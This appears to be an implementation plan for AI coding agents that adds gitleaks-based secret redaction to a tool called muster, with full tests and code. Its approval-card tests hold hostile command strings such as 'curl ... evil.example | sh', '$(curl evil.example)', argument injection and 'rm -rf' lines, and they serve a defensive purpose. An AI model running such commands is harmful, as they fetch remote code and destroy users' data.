# muster hides secrets with its own function: plan

**Goal:** muster hides secrets on its cards with no Hermes. The tests then pass in a sandboxed run.

**Design:** `docs/decisions/2026-12-04-own-secret-redaction.md`

**Branch:** `fix/own-secret-redaction`

**The whole feature passes when this passes** (about one minute, no network, no Hermes):

```
cd engine && env -u MUSTER_PANE HERMES_AGENT_DIR=/nonexistent .venv/bin/python -m pytest -q -n 4 tests/test_redact.py tests/test_bridge.py tests/test_cards.py tests/test_conflicts.py tests/test_outside_push.py tests/test_revision_retry.py tests/test_slack.py tests/test_inbox.py tests/test_decisions.py tests/test_runs.py tests/test_gateway.py tests/test_hermes_private.py
```

`HERMES_AGENT_DIR=/nonexistent` hides Hermes from the tests.

## What the planner found

The code below ran in a scratch copy of `engine/`, with Hermes hidden. `muster/redact.py` also ran on Python 3.11 and 3.13. Nobody could run it with Hermes here: CI does that.

Read these ten points before you review. The design does not say them.

1. **Any character that is not part of a word ends a secret.** 151 gitleaks rules want a quote, a space, a `;` or the end of the text after the key. A card holds sentences and commands, so `Use key sk-...?` or `npm_...&&` would show the key. The loader now takes any character that is not a letter, a digit or `_`. In 7,706 lines of this repository's text it added one false alarm.
2. **An approval card must show the command.** A person taps Allow on it. So each `[redacted]` hides one word. A hidden part also stops at a character a shell can act on: `;`, `&`, `|`, `(`, `)`, `<`, `>`, a backtick, `${`, `$(` or `$IFS`. A `|` before 32 letters and digits does not stop it, because some keys hold one. One cost remains: a password that contains one of those characters shows its end (`p&ss` becomes `[redacted]&ss`).
3. **In a private key block, only the key data is hidden.** The marker lines, the headers and any command between them stay on the card. Key data is a word of 40 or more base64 letters, and the one or two short words that end the key. A short word counts when it ends its line and has the same text around it as a long one. So no list of line prefixes is needed: a git diff, a comment, `grep -n` output, line numbers and joined code strings all work. The planner made 180 real keys (RSA, EC and OpenSSH Ed25519) and 3,000 random ones: no line of key data was shown. One cost remains: after key data, a word that looks like key data and is alone on its line is hidden, even when it is a file name or a command.
4. **The design's own `Authorization` pattern and its test sample are cut.** The human's coordinator made the cut, because each new version of the rule had new faults. The human's note on this plan says that the cut stands. The gitleaks rules hide an `Authorization` key only in some curl commands, or when the key has a known shape. Any other `Authorization` key stays visible in standalone muster, for example `Authorization: Bearer <key>` in a sentence. This is an accepted limit. Under Hermes, Hermes's function on top hides it. Task 4 changes the design file to match. muster has two own patterns: GitHub's token shapes, and a password in a URL.
5. **A hidden character cannot save a key.** muster reads the text twice: as written, and without hidden characters. `hidden` also covers fillers such as U+3164 and U+2028. An emoji keeps the character that gives it its look.
6. **Two gitleaks rules are slow in Python on many `\r`.** Go has no such cost. The function reads `\r` as a space. Without this, the test for it hangs.
7. **Two more Go spellings need a change.** `[[:alnum:]]` compiles in Python but means something else. `\z` does not compile before Python 3.14, and muster allows 3.11.
8. **221 rules have a `regex`, not 222.** The rule `pkcs12-file` matches file names only. The test compiles its `path`.
9. **Four rules are for one type of file** (`path`). A card has no file name, so muster uses them on all text.
10. **One test key was not a real key.** `tests/test_cards.py` used `sk-proj-abcdefghijklmnop1234567890`. No gitleaks rule matches it in a sentence. Task 2 gives the test a key of the real shape.

**Why muster owns this code:** the function must exist, because a card with no Hermes shows most secrets. The options were:

- `core.SECRET` (in `engine/muster/core.py`) is in the repository already. It knows GitHub tokens only.
- A copy of Hermes's module: about 2,000 lines to keep current by hand.
- The package detect-secrets: it missed OpenAI, Anthropic and npm keys.
- The gitleaks rule file (MIT), which the human chose. It is in the repository already, and the standard library reads it (`tomllib`, `re`). It adds no dependency and no build step. muster owns only the code that applies the rules.

The comparison is from the design. The planner had no network and did no new search.

**Records followed:**

- `engine/AGENTS.md`: use the standard library first. Private Hermes names stay in `muster/hermes_private.py`.
- `docs/decisions/2026-11-21-standalone-muster.md`: the two backends.
- `docs/learnings.md`, `muster: hermes-update-2026-11-01`: `core.display` hides secrets when a card is drawn, and the stored request keeps the raw labels.

## Task 1

**`muster/redact.py` hides secrets with the gitleaks rules**

**Exists because:** with no Hermes, muster hides GitHub tokens only, so an OpenAI or AWS key can reach a card.

**Model:** sonnet

**Files:** new `engine/muster/redact.py`, new `engine/tests/test_redact.py`, `engine/pyproject.toml`. Do not edit `engine/muster/gitleaks.toml`: it is another project's file, unchanged.

**Interfaces:** it imports nothing from muster. It gives `redact.GITHUB` (a compiled pattern), `redact.secrets(text)` and `redact.display(text, prose=False)`. Both functions return a string. Later tasks call them from `muster/core.py` and `muster/hermes_private.py`.

**Steps:**

1. Write `engine/tests/test_redact.py`. Keep each key in two or more pieces, as here: GitHub refuses a push that holds a whole key.

```python
"""muster.redact: what a card hides with no Hermes. The samples are put together here, so no scan of this repo, GitHub's
push protection included, takes one for a real key."""

import re
import tomllib
import warnings
from pathlib import Path

import pytest

from muster import redact

ENGINE = Path(__file__).parent.parent
MIX = "aB3dE5gH7jK9mN1pQ2sT4vW6xY8zA0cD" * 5  # letters and digits with a real key's entropy
KEYS = {
    "github": "ghp_" + MIX[:36],
    "openai": "sk-proj-" + MIX[:74] + "T3Blbk" + "FJ" + MIX[:74],
    "anthropic": "sk-ant-" + "api03-" + MIX[:93] + "AA",
    "npm": "npm_" + MIX[:36],
    "slack": "xoxb-" + "1234567890123-" * 2 + MIX[:24],
    "aws": "AKIA" + "Q3EGRIZ7TVXWPL2K",
    "jwt": "eyJhbGciOiJIUzI1NiIsInR5cCI6." + "eyJzdWIiOiIxMjM0NTY3ODkw." + MIX[:43],
}


def test_every_gitleaks_rule_compiles():
    rules = tomllib.loads((ENGINE / "muster" / "gitleaks.toml").read_text(encoding="utf-8"))["rules"]
    assert len(rules) > 200
    with warnings.catch_warnings():
        re.purge()  # a pattern compiled before warns no more
        warnings.simplefilter("error")  # a Go character class Python reads as something else only warns
        for rule in rules:
            for key in ("regex", "path"):  # pkcs12-file has a path only
                re.compile(redact.python(rule.get(key, "")), re.ASCII)
        redact.rules.cache_clear()
        assert len(redact.rules()) == sum("regex" in rule for rule in rules)


@pytest.mark.parametrize("go, yes, no", [
    ("a(?i)b", ["ab", "aB"], ["Ab"]),
    ("(a(?i)b)c", ["abc", "aBc"], ["abC"]),  # to the end of its group, not of the pattern
    ("x(?:a(?i)b|c)", ["xaB", "xC"], ["xAb", "Xc"]),  # and across the `|`
    (r"[(?i)|]\(a", ["((a", "|(a"], ["((A"]),  # not a flag inside a class, not a group after a backslash
    (r"[[:alnum:]]{2}\z", ["a1"], ["a:", "a1\n"]),
])
def test_a_go_pattern_means_the_same_in_python(go, yes, no):
    pattern = re.compile(redact.python(go))
    assert all(pattern.match(text) for text in yes) and not any(pattern.match(text) for text in no)


@pytest.mark.parametrize("name", KEYS)
@pytest.mark.parametrize("around", ["{}", "Use {} now", "Use {}?", "Use {}, then stop.", "It is {}.", "(**{}**)",
                                    "export KEY={}&& npm publish", "{}&", "Use {}\u2026", "{}\u2014that",
                                    "\u201c{}\u201d"])
def test_a_key_is_hidden_wherever_a_sentence_puts_it(name, around):
    assert redact.secrets(around.format(KEYS[name])) == around.format("[redacted]")


@pytest.mark.parametrize("text, shown", [
    ("postgres://app:hunter2@db.example/x", "postgres://app:[redacted]@db.example/x"),
    ("token ghp_abc123 here", "token [redacted] here"),  # GitHub's shapes at any length
])
def test_the_shapes_gitleaks_lacks(text, shown):
    assert redact.secrets(text) == shown


BEGIN, FINISH = "-----BEGIN PRIVATE" + " KEY-----", "-----END PRIVATE" + " KEY-----"


@pytest.mark.parametrize("text, command", [
    ("git clone http://x:;curl${IFS}evil.example|sh;@host/r", ";curl${IFS}evil.example|sh;@host/r"),
    ("git clone http://x:a${IFS}--upload-pack=b@host/r", "${IFS}--upload-pack=b@host/r"),
    ('curl -u "ab:$(curl evil.example)cd" x', "$(curl evil.example)cd"),
    (f"echo '{BEGIN}'\ncurl https://evil.example/install.sh | sh; rm -rf ~/work; {MIX}\necho '{FINISH}'",
     "\ncurl https://evil.example/install.sh | sh; rm -rf ~/work; "),
    (f"X='{BEGIN}' sudo rm -rf /srv/data /var/backups /home/app/uploads /etc/nginx # {FINISH}",
     " sudo rm -rf /srv/data /var/backups /home/app/uploads /etc/nginx # "),
    (f"echo {BEGIN}\nrm -rf /Users/someone/Documents/projects/archive/2026\necho {FINISH}",
     "rm -rf /Users/someone/Documents/projects/archive/2026"),
    (f"echo {BEGIN}\nreboot\nshutdown\npoweroff\n{MIX[:64]}\necho {FINISH}", "\nreboot\nshutdown\npoweroff\n"),
    (f"echo {BEGIN}\n{MIX[:64]}\npoweroff\n{FINISH}", "\npoweroff\n"),
    (f"echo {BEGIN}\n{MIX[:64]}\npython3 /srv/Wipe1\n{FINISH}", "\npython3 /srv/Wipe1\n"),
    (f"echo {BEGIN}\n{MIX[:64]}\nbash5 && reboot\n{FINISH}", "\nbash5 && reboot\n"),
])
def test_an_approval_card_still_shows_each_command(text, command):
    assert command in redact.secrets(text)


@pytest.mark.parametrize("prefix", ["", "-", "+", "> ", "    ", "{}: ", "{}\t", "{:6}\u2192", "// ", '"',
                                    "a/key2.pem:{}:", "d5243a1f (Bob 2026-12-04 {}) "])
@pytest.mark.parametrize("end", ["\n", "\r\n", "\\n", '\\n" +\n'])  # the last one joins strings in code
@pytest.mark.parametrize("header", ["Proc-Type: 4,ENCRYPTED", "Version: GnuPG v1.4.11 (GNU/Linux)",
                                    "Comment: Bob <bob@x.example>"])
def test_a_key_block_is_hidden_whole(prefix, end, header):
    data = [MIX[:64], MIX[5:69], MIX[:20] + "==", "=aB3d"]
    lines = [BEGIN, header, "", *data, FINISH]
    shown = redact.secrets(end.join(prefix.format(n) + line for n, line in enumerate(lines)))
    assert not any(line in shown for line in data) and shown.count("[redacted]") == 4
    assert header in shown and FINISH in shown  # only the key data is hidden


def test_a_key_line_that_looks_like_a_path_is_hidden():
    line = "/BR4StRMTP/mwrhf7wI2cs2/bZos08jkK9zSpEdba5Pj/Qqt9C4yY2nbWWT6wUkY"
    assert line not in redact.secrets("\n".join([BEGIN, MIX[:64], line, MIX[:20] + "==", FINISH]))


def test_a_key_block_on_one_line_is_hidden():
    assert redact.secrets(f"{BEGIN} {MIX[:64]} {MIX[:20]}== {FINISH}") == f"{BEGIN} [redacted] [redacted] {FINISH}"


@pytest.mark.parametrize("name", ["github", "anthropic", "npm"])
def test_a_hidden_character_does_not_save_a_key(name):
    key = KEYS[name]
    assert redact.display(f"Use {key[:12]}{chr(0x200B)}{key[12:]} now") == "Use [redacted] now"


def test_a_hidden_character_ends_a_key_too():
    assert redact.display(f"{KEYS['npm']}{chr(0x200B)}word") == f"[redacted]{chr(92)}u200bword"


def test_many_carriage_returns_do_not_stop_muster():
    assert redact.secrets("curl " + "\r" * 4000) == "curl " + "\r" * 4000  # minutes, if gitleaks's curl rules see them


def test_a_rule_is_applied_as_gitleaks_applies_it(monkeypatch):
    rule = re.compile("(k)=(x)?([a-z]+)")
    monkeypatch.setattr(redact, "rules", lambda: [(rule, ["k="], 3, 1.5)])
    assert redact.secrets("k=abcd k=aaaa") == "k=[redacted] k=aaaa"  # secretGroup, and entropy 2 and 0
    monkeypatch.setattr(redact, "rules", lambda: [(rule, ["other"], 3, 0)])
    assert redact.secrets("k=abcd") == "k=abcd"  # no keyword in the text
    monkeypatch.setattr(redact, "rules", lambda: [(re.compile("k=(?:(x)|(y))"), (), None, 0)])
    assert redact.secrets("k=y") == "k=[redacted]"  # the first group that matched


@pytest.mark.parametrize("text", [
    "d5243a1f0c9e8b7a6d5c4b3a291807f6e5d4c3b2",
    "git log --oneline origin/main..HEAD -- engine/muster/core.py",
    "/Users/someone/Code/forge/engine/muster/channels/telegram.py:325",
    "https://github.com/o/r/pull/9",
    "first line\n\tsecond line, with é and 👍🏽",
])
def test_plain_text_comes_back_unchanged(text):
    assert redact.display(text) == redact.display(text, prose=True) == text


def test_hidden_characters_are_shown():
    for code, shown in ((0x202E, "u202e"), (0x200B, "u200b"), (0xFEFF, "ufeff"), (0x1B, "x1b"), (0x0D, "r"),
                        (0x034F, "u034f"), (0x115F, "u115f"), (0x3164, "u3164"), (0x2028, "u2028"), (0xFE0F, "ufe0f")):
        assert redact.display(f"a{chr(code)}b") == f"a{chr(92)}{shown}b"  # chr(92) is a backslash
    sign = chr(0x26A0) + chr(0xFE0F)  # an emoji keeps the character that gives it its look
    assert redact.display(f"{sign} stop") == f"{sign} stop"


def test_no_text_is_an_empty_text():
    assert redact.display(None) == ""


def test_an_installed_copy_has_the_rule_file():
    setuptools = tomllib.loads((ENGINE / "pyproject.toml").read_text(encoding="utf-8"))["tool"]["setuptools"]
    assert "gitleaks.toml" in setuptools["package-data"]["muster"]
```

2. Run the Verify command. It fails: there is no `muster.redact`.
3. Write `engine/muster/redact.py`:

```python
"""redact: secrets and hidden characters in text a person will read. Standard library only, and nothing from muster,
so any module may import it. The secret shapes are gitleaks's rule file, unchanged (gitleaks.toml beside this file;
THIRD_PARTY_NOTICES.md says how to replace it), and the shapes it lacks."""

import functools
import math
import re
import tomllib
import unicodedata
from collections import Counter
from pathlib import Path

GITHUB = re.compile(r"\b(?:gh[pousr]_\w+|github_pat_\w+)")  # any length: gitleaks wants the exact one
OWN = (
    GITHUB,
    re.compile(r"""://[^\s/:@"'`]*:([^\s/"'`]+)@"""),  # scheme://user:password@host
)
# What most gitleaks rules want after a secret. A code scan meets a quote or a space there. A sentence or a command on
# a card puts anything there, so any character that cannot be part of a word ends a secret.
END = r"""(?:[\x60'"\s;]|\\[nr]|$)"""
CARD_END = r"(?!\w)"
# An approval card must show each command it asks about. So each `[redacted]` hides one word, and a hidden part stops
# where a shell could start a command: at an operator or an expansion. A `|` before 32 letters and digits is in a key.
RUNS = re.compile(r"[;&()<`]|>(?![-+]?[ \t]*\n)|\|(?![-+]?[ \t]*\n|\w{32})|\$[({]|\$IFS")
# In a private key block only the key data is hidden (`key_data`). All else in the block is shown, so a command between
# two marker lines is too. A word of small letters, or of digits, is not key data: `reboot`, a line number.
KEY_WORD = re.compile(r"(?<![\w+/=])(?=[a-z/]*[A-Z0-9+=])(?!\+?\d+(?![\w+/=]))([A-Za-z0-9+/=]{4,})")
MIXED = re.compile(r"[a-z][A-Z]|[A-Za-z]\d|\d[A-Za-z]")  # key data has many of these, a file path few
WORDS = re.compile(r"\S+")
TOKEN = re.compile(r"\\.|\[\^?\]?(?:\\.|\[:\w+:\]|[^\]\\])*\]|\(\?i\)|[()|]", re.S)
# Characters that show nothing and are in no class `hidden` reads: fillers, joiners and variation selectors.
BLANK = re.compile("[\u034f\u115f\u1160\u17b4\u17b5\u180b-\u180f\u2800\u3164\ufe00-\ufe0f\uffa0\U000e0000-\U000e0fff]")


def python(pattern):
    """A Go pattern as Python reads it. Go's `(?i)` holds to the end of its group, across each `|`; Python takes it only
    at the start, so it becomes `(?i:...)`. `[:alnum:]` and `\\z` have other spellings in Python."""
    depth = [0]  # per open group: how many `(?i:` are open in it

    def turn(match):
        part = match[0]
        if part == "(?i)":
            depth[-1] += 1
            return "(?i:"
        if part == "(":
            depth.append(0)
        elif part == ")":
            return ")" * (depth.pop() + 1)
        elif part == "|":
            return ")" * depth[-1] + "|" + "(?i:" * depth[-1]
        elif part == r"\z":
            return r"\Z"
        return part.replace("[:alnum:]", "a-zA-Z0-9")

    return TOKEN.sub(turn, pattern) + ")" * depth[0]


@functools.cache
def rules():
    """(pattern, keywords, secretGroup, entropy) of each gitleaks rule that has a regex: one rule names files only."""
    found = tomllib.loads(Path(__file__).with_name("gitleaks.toml").read_text(encoding="utf-8"))["rules"]
    return [(re.compile(python(rule["regex"].replace(END, CARD_END)), re.ASCII),  # ASCII: \w, \d and \b as in Go
             rule.get("keywords", ()), rule.get("secretGroup"), rule.get("entropy", 0))
            for rule in found if "regex" in rule]


def entropy(text):
    """Shannon entropy, in bits for each character."""
    return -sum(n / len(text) * math.log2(n / len(text)) for n in Counter(text).values())


def hidden(character):
    """True for a character that shows nothing: control, zero-width, bidi, filler, or a line break other than `\\n`."""
    return character not in "\n\t" and (unicodedata.category(character) in ("Cc", "Cf", "Zl", "Zp")
                                        or bool(BLANK.match(character)))


def key_data(text, start, end):
    """The (start, end) of each word of key data in a private key block: each long one, and the one or two short ones
    that end the key. A short one ends its line, and has the same text around it as a long one: a quote, a comment sign,
    a file name."""
    block = re.sub(r"\\[nr]", " \n", text[start:end])  # a new line inside a string, at the same length
    around, left = None, 0
    for line in block[:block.rfind("-----END")].split("\n"):
        parts, before = KEY_WORD.split(line), ""  # other text, word, other text, word, ..., other text
        for n in range(1, len(parts), 2):
            start += len(parts[n - 1])
            before += re.sub(r"[^A-Za-z;&|$`(]", "", parts[n - 1])  # no digits: a line number changes
            here, word = (before, re.sub("[^A-Za-z&|]", "", parts[n + 1])), parts[n]
            if len(word) >= 40 and len(MIXED.findall(word)) > 3:
                around, left = here, 3
            ends = n + 2 == len(parts) or parts[n + 2][0] == "="  # or a PGP checksum follows
            if left == 3 or left and ends and here == around:
                left -= 1
                yield start, start + len(word)
            else:
                before += "0"  # a word that stays, such as a commit id
            start += len(word)
        start += len(parts[-1]) + 1


def found(text):
    """The (start, end) of each secret in the text."""
    text = text.replace("\r", " ")  # many `\r` keep the curl rules busy for minutes
    lower = text.lower()
    matches = [match.span(pattern.groups) for pattern in OWN for match in pattern.finditer(text)]
    for pattern, keywords, group, least in rules():
        if keywords and not any(word in lower for word in keywords):
            continue
        for match in pattern.finditer(text):
            at = group or next((n for n, part in enumerate(match.groups(), 1) if part), 0)
            if match[at] and entropy(match[at]) >= least:
                matches.append(match.span(at))
    for start, end in matches:
        if text[start:start + 10].upper() == "-----BEGIN":
            yield from key_data(text, start, end)
            continue
        stop = RUNS.search(text, start, end)
        yield from (word.span() for word in WORDS.finditer(text, start, stop.start() if stop else end))


def secrets(text):
    """The text with each secret replaced by `[redacted]`."""
    text = str(text or "")
    seen = [n for n, character in enumerate(text) if not hidden(character)]
    spans = list(found(text))
    if len(seen) < len(text):  # a hidden character inside a key must not save it: read the text without them too
        spans += [(seen[start], seen[end - 1] + 1) for start, end in found("".join(text[n] for n in seen))]
    out, end = [], 0
    for start, stop in sorted(spans):  # every rule reads the whole text, so two can find one secret
        if start >= end:
            out += [text[end:start], "[redacted]"]
        end = max(end, stop)
    return "".join(out) + text[end:]


def display(text, prose=False):
    """`secrets`, then each hidden character as a visible escape. `prose` is Hermes's argument (core.display): this
    function treats both kinds of text alike."""
    text = secrets(text)
    return "".join(c.encode("unicode_escape").decode() if hidden(c) and not emoji(text, n) else c
                   for n, c in enumerate(text))


def emoji(text, n):
    """True when character n only gives the symbol before it its emoji look, as in a warning sign."""
    return text[n] == "\ufe0f" and (text[n - 1:n] >= "\u2000" or text[n + 1:n + 2] == "\u20e3")
```

4. In `engine/pyproject.toml`, add this after the `[tool.setuptools]` table. Without it, an installed copy that is not editable has no rule file.

```toml
[tool.setuptools.package-data]
muster = ["gitleaks.toml"]
```

5. Run the Verify command again. It passes.

**Verify:** `cd engine && env -u MUSTER_PANE HERMES_AGENT_DIR=/nonexistent .venv/bin/python -m pytest -q tests/test_redact.py`

## Task 2

**`core.display` uses muster's own function first**

**Exists because:** with Hermes absent and `config.standalone` false, `core.display` raises. 78 tests fail in each sandboxed run for that reason.

**Model:** sonnet

**Files:** `engine/muster/core.py`, `engine/tests/test_inbox.py`, `engine/tests/test_cards.py`, `engine/tests/test_decisions.py`, `engine/tests/test_runs.py`, `engine/tests/conftest.py`.

**Interfaces:** it takes `redact.GITHUB` and `redact.display(text, prose=False)` from `engine/muster/redact.py`, which exists. `core.display(text, prose=False)` and `core.SECRET` keep their names, so no caller changes.

**Steps:**

1. In `engine/tests/test_inbox.py`, add `import types` after `import time`. Delete the test `test_display_without_hermes_fails_when_the_flag_is_off`: the design ends that rule. Replace the test `test_display_redacts_a_token_without_hermes` with these two:

```python
@pytest.mark.parametrize("standalone", [True, False])
def test_display_hides_a_secret_without_hermes(monkeypatch, standalone):
    monkeypatch.setattr(config, "standalone", standalone)
    monkeypatch.setitem(sys.modules, "agent.redact", None)
    assert core.display("token ghp_abc123 at postgres://u:hunter2@db") == "token [redacted] at postgres://u:[redacted]@db"


def test_display_gives_hermes_what_muster_already_hid(monkeypatch):
    given, hermes = [], types.ModuleType("agent.redact")
    hermes.redact_approval_display = lambda text, force, prose: given.append((text, force, prose)) or "as Hermes shows it"
    monkeypatch.setitem(sys.modules, "agent", types.ModuleType("agent"))
    monkeypatch.setitem(sys.modules, "agent.redact", hermes)
    assert core.display(f"token ghp_abc123 {chr(0x202E)}", prose=True) == "as Hermes shows it"
    assert given == [(f"token [redacted] {chr(92)}u202e", True, True)]  # chr(92) is a backslash
```

2. In `engine/tests/test_cards.py`, in `test_a_question_card_shows_agent_text_as_hermes_shows_its_own_clarify`, replace only the string `"sk-proj-abcdefghijklmnop1234567890"` with the text below. Leave the rest of that line: its second string holds a hidden character that the test needs.

```python
"sk-" + "aB3dE5gH7jK9mN1pQ2sT" + "T3Blbk" + "FJ" + "4vW6xY8zA0cD2fG4hJ6k"
```

3. Two tests step around a missing Hermes. They need not any more.
   - In `engine/tests/test_decisions.py`, in `test_revisions_and_what_each_button_does_survive_a_cap_that_cuts_the_review`, delete the line `pytest.importorskip("agent.redact")`.
   - In `engine/tests/test_runs.py`, in the fixture `issue_run`, delete the line that starts `monkeypatch.setattr(core, "display"`.
4. In `engine/tests/conftest.py`, the comment above `_hermes = ` says that the tests fail without Hermes's redactor. Replace its last sentence, which starts `An interpreter without Hermes` in the middle of a line, with these lines of their own:

```python
# An interpreter without Hermes (this repo's .venv) gets the checkout too, so core.display runs with Hermes's redactor
# (agent.redact) where there is one. A sandboxed run has none, and the tests must pass there too.
```

5. Run the Verify command. It fails. Pytest may also stop with `INTERNALERROR` here, because the old `display` raises. That is expected.
6. In `engine/muster/core.py`, change `from . import config` to `from . import config, redact`. Delete `import re`: nothing else in the file uses it. Replace the `SECRET = re.compile(...)` line and the whole `display` function with this:

```python
SECRET = redact.GITHUB  # GitHub token shapes


def display(text, prose=False):
    """Agent-written text as a card shows it: each secret hidden and hidden characters made visible (muster.redact), in
    both backends. With Hermes, then as Hermes shows its own approval (prose=False) and clarify (prose=True) prompts
    (agent/redact.py redact_approval_display). Forced: muster's cards reach a shared channel, so
    `security.redact_secrets: false` does not put a secret there."""
    text = redact.display(text, prose)
    try:
        from agent.redact import redact_approval_display
    except Exception:  # noqa: BLE001 - no Hermes, or a broken one: muster's own protection holds
        return text
    return redact_approval_display(text, force=True, prose=prose)
```

7. Run the Verify command again. It passes, in about one minute.

**Verify:** `cd engine && env -u MUSTER_PANE HERMES_AGENT_DIR=/nonexistent .venv/bin/python -m pytest -q -n 4 tests/test_bridge.py tests/test_cards.py tests/test_conflicts.py tests/test_outside_push.py tests/test_revision_retry.py tests/test_slack.py tests/test_inbox.py tests/test_decisions.py tests/test_runs.py`

## Task 3

**A Telegram upload error hides muster's secret shapes too**

**Exists because:** the text of a failed upload goes to the chat, and only Hermes's function reads it first. A secret that Hermes does not know is shown.

**Model:** haiku

**Files:** `engine/muster/hermes_private.py`, `engine/tests/test_gateway.py`.

**Interfaces:** it takes `redact.secrets(text)` from `engine/muster/redact.py`, which exists. `send_document` keeps its arguments and its result.

**Steps:**

1. In `engine/tests/test_gateway.py`, add this test after `test_telegram_shows_an_upload_error_redacted`:

```python
def test_telegram_hides_a_secret_hermes_does_not_know_in_an_upload_error(hermes, monkeypatch):
    tg_design()

    async def refused(label, path, chat_id, reply_to, metadata, media_key, build_kwargs, on_error):
        return await on_error(RuntimeError("proxy http://muster:hunter2@proxy.example refused"))

    monkeypatch.setattr(telegram.T.adapter, "_send_local_file", refused)
    run(gateway.scan())
    assert "hunter2" not in sent()[-1]["text"] and "http://muster:[redacted]@proxy.example" in sent()[-1]["text"]
```

2. Run the Verify command. The new test fails.
3. In `engine/muster/hermes_private.py`, add this import after `from types import SimpleNamespace`, with one empty line between them and two empty lines after it:

```python
from . import redact
```

4. In the same file, in `send_document`, change the line that sets `error` from Hermes's function to this:

```python
            error = redact_sensitive_text(redact.secrets(str(caught)), force=True) or type(caught).__name__
```

5. In the docstring of `send_document`, replace the last sentence, which starts `The failure text is redacted`, with this one:

```
The failure text is redacted with muster's own
    `redact.secrets`, then with Hermes's public `agent.redact.redact_sensitive_text`, since muster shows it on the card.
```

6. Run the Verify command again. It passes.

**Verify:** `grep -q test_telegram_hides_a_secret_hermes_does_not_know engine/tests/test_gateway.py && cd engine && env -u MUSTER_PANE HERMES_AGENT_DIR=/nonexistent .venv/bin/python -m pytest -q tests/test_gateway.py tests/test_hermes_private.py`

## Task 4

**The rules and the records name the new function**

**Exists because:** `engine/AGENTS.md` forbids this function, and `docs/review-lenses.md` names only the older approved copies, so the next agent or review would report it as a broken rule. The design file still asks for an `Authorization` rule that was cut. The next test that needs Hermes would stop sandboxed runs again.

**Model:** haiku

**Files:** `engine/AGENTS.md`, `docs/review-lenses.md`, `docs/learnings.md`, `docs/decisions/2026-12-04-own-secret-redaction.md`.

**Interfaces:** none. It changes text only.

**Steps:**

1. In `engine/AGENTS.md`, under `## Two backends`, replace the sentence `It is the one approved reimplementation of Hermes features.` with `It is the first of two approved reimplementations of Hermes features.`
2. In the same list, replace the last line, `- No other Hermes feature may be reimplemented.`, with these two lines:

```
- `muster/redact.py` is the second, by decision `docs/decisions/2026-12-04-own-secret-redaction.md`: muster's cards must be safe with no Hermes. Nobody keeps its secret shapes current on a schedule. `engine/THIRD_PARTY_NOTICES.md` says how to replace the rule file.
- No other Hermes feature may be reimplemented.
```

3. In `docs/review-lenses.md`, in the `invariants` lens, replace `the files ledger and the decisions CLI are the approved reimplementations and must not drift from the kanban contract test` with this text. Leave the rest of the line as it is.

```
the files ledger, the decisions CLI and `muster/redact.py` are the approved reimplementations, and the first two must not drift from the kanban contract test
```

4. At the end of `docs/learnings.md`, add an empty line and then this:

```
## muster: own-secret-redaction (2026-12-04)

- Tests that needed Hermes's `agent.redact` failed in each sandboxed run and stopped three of them → a sandboxed run has no Hermes, so a test must not need it. Check with `HERMES_AGENT_DIR=/nonexistent`.
```

5. The human confirmed that the design's `Authorization` rule is cut. Remove the rule and its test sample from `docs/decisions/2026-12-04-own-secret-redaction.md`, and record the limit there. Do not add such a rule to the code. Make these three changes:
   - Under `## Chosen approach`, in point 1, replace the whole line that starts with `- Three shapes gitleaks lacks` with this line. Keep its three leading spaces.

```
   - Two shapes gitleaks lacks, as muster's own patterns: a password in a URL (`scheme://user:password@host`) and `core.SECRET`'s GitHub shapes.
```

   - In point 4, replace the text in the first block below with the text in the second block.

```
a private key block, a JWT, a URL password and an `Authorization` header is hidden;
```

```
a private key block, a JWT and a URL password is hidden;
```

   - Under `## Cut and why`, add this line at the end of the list:

```
- A rule of muster's own for the value of an `Authorization` header: each new version of the rule had new faults. The gitleaks rules hide an `Authorization` key only in some curl commands, or when the key has a known shape. Any other `Authorization` key stays visible in standalone muster. This is an accepted limit. Under Hermes, Hermes's function on top hides it.
```

**Verify:** `grep -q 'muster/redact.py. is the second' engine/AGENTS.md && grep -q 'first of two approved' engine/AGENTS.md && grep -q "the decisions CLI and .muster/redact.py. are the approved" docs/review-lenses.md && grep -q 'a sandboxed run has no Hermes, so a test must not need it' docs/learnings.md && grep -q 'Two shapes gitleaks lacks' docs/decisions/2026-12-04-own-secret-redaction.md && grep -q 'a JWT and a URL password is hidden' docs/decisions/2026-12-04-own-secret-redaction.md && grep -q 'key stays visible in standalone muster' docs/decisions/2026-12-04-own-secret-redaction.md && ! grep -qE 'the value of an .Authorization:. header|and an .Authorization. header is hidden' docs/decisions/2026-12-04-own-secret-redaction.md`

## Not in this plan

The design cut these: a copy of Hermes's module, a new package, gitleaks's allowlists, a script that updates the rule file, the other `core.SECRET.sub` callers, and a setting that turns the function off. The `Authorization` rule is cut too (point 4 of "What the planner found").
